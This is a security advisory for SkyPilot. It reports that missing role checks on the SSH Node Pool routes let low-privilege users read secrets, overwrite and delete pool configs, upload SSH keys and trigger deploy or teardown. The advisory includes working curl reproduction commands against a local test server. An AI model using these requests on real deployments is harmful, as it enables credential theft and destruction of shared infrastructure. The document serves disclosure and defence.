# GHSA-jm7x-wgc3-gfv3

*Canonical version: <https://sfwani.github.io/advisories/ghsa-jm7x-wgc3-gfv3/>*

**Missing authorization on SSH Node Pool routes lets non-admin users modify, delete, deploy and tear down shared node pools**

| | |
|:--|:--|
| Advisory | [GHSA-jm7x-wgc3-gfv3](https://github.com/skypilot-org/skypilot/security/advisories/GHSA-jm7x-wgc3-gfv3) |
| CVE | not assigned |
| Severity | High (8.8) |
| CVSS vector | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| CWE | CWE-862 (Missing Authorization) |
| Published | 2026-12-21 |

### Affected versions

| Package | Ecosystem | Vulnerable | Fixed in |
|:--|:--|:--|:--|
| `skypilot` | pip | >= 0.10.0, < 0.14.2 | n/a |
| `skypilot-nightly` | pip | < 1.0.0.dev20261028 | n/a |

## Details

## Summary
The `/ssh_node_pools/*` routes manage a global, non-workspace-scoped resource: the SSH Node Pool registry, its stored SSH keys, and the deploy/teardown of k3s on the managed on-prem/BYO nodes. None of these routes appear in the default `user`-role RBAC blocklist, and the role uses blocklist (default-allow) semantics. As a result, any authenticated lowest-privilege `user`-role account can read, overwrite and delete the server-wide pool config, upload SSH key files, and trigger the API server to SSH into pool hosts to run or tear down k3s. The update path stores the submitted config without validation.

## Patches
Fixed in 0.14.2. All SSH Node Pool write and key routes are admin-only, and reads by non-admins have credentials redacted.

## Affected
Versions `>= 0.10.0, < 0.14.2`. Fixed in 0.14.2. `sky/users/rbac.py`, `sky/ssh_node_pools/server.py`, `sky/ssh_node_pools/core.py`.

## Steps to Reproduce

### Setup
```
docker run -d --name sky --user root -p 127.0.0.1:46580:46580 <image> \
  sh -c 'exec sky api start --deploy --enable-basic-auth --host 0.0.0.0 --foreground'
curl -su skypilot:skypilot -X POST http://127.0.0.1:46580/users/create \
  -H 'Content-Type: application/json' -d '{"username":"mallory","password":"mallorypass","role":"user"}'
```
As admin, create a pool config that contains a sudo/SSH password and an identity_file path.

### Attack (as mallory, role=user)
```
# read the global pool config (incl. secrets):
curl -su mallory:mallorypass http://127.0.0.1:46580/ssh_node_pools
# overwrite it:
curl -su mallory:mallorypass -X POST http://127.0.0.1:46580/ssh_node_pools -H 'Content-Type: application/json' -d '<attacker pool config>'
# upload an SSH key, and delete a pool:
curl -su mallory:mallorypass -X POST http://127.0.0.1:46580/ssh_node_pools/keys -d '<key>'
curl -su mallory:mallorypass -X DELETE http://127.0.0.1:46580/ssh_node_pools/<name>
```

### Observed (captured)
All four operations returned 200 and the changes landed (overwrite replaced the pool with attacker values; delete left `{}`). Negative control: the same token on the blocklisted `/users/create` returned 403, confirming RBAC is enforcing and these routes are simply absent from the blocklist.

## Root cause
`sky/users/rbac.py`, `_DEFAULT_USER_BLOCKLIST` (lines 15 to 55) contains only workspace/user CUD and debug-dump entries; no `/ssh_node_pools*` entry exists. The role is evaluated with blocklist semantics (`sky/users/permission.py`), so any unlisted route is allowed. The router mounts at the top-level `/ssh_node_pools` prefix (`sky/server/server.py:1419`), outside the `/api/` and `/dashboard/` short-circuit, so the RBAC middleware runs and the blocklist is the only gate. `sky/ssh_node_pools/core.py:46` `update_pools` stores the submitted dict without calling `_validate_pool_config` (validation lives only in the unused `add_or_update_pool`). Deploy/down (`core.ssh_up` to `sky/ssh_node_pools/deploy/deploy.py`) is scheduled with only `auth_user`, no ownership or admin gate.

## Impact
Any authenticated low-privilege user can take over, destroy or redeploy the organization's shared SSH-managed Kubernetes infrastructure. Deleting a pool config is not auto-recoverable (an admin must restore from an external backup). Triggering deploy/down makes the server SSH into separately administered hosts with server-held credentials and uninstall or reinstall k3s on them.

## Suggested fix
Add every `/ssh_node_pools*` route (GET, POST, the key routes, deploy, down, DELETE) to the admin-only set, i.e. to `_DEFAULT_USER_BLOCKLIST` (or require the admin role on the router). Call `_validate_pool_config` on the update path. Redact secret fields from any read response (see GHSA-gp9p-w5q7-vx83).

## CVSS and CWE
Confident, fully live-proven (control-plane CRUD, key upload, config/credential disclosure, config delete): `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = 8.8 High.
Arguable ceiling if the server-driven k3s teardown of the separately administered pool hosts is credited as a cross-authority effect (code-reachable, not live-fired here): `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` = 9.9.
Maintainer assessment: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = 8.8 High. Scope is Unchanged: the API server is already authorized to use its cloud and Kubernetes credentials, so taking it over does not cross into another authority (CVSS 3.1 User Guide, section 3.5, example 10).
CWE-862 (Missing Authorization).
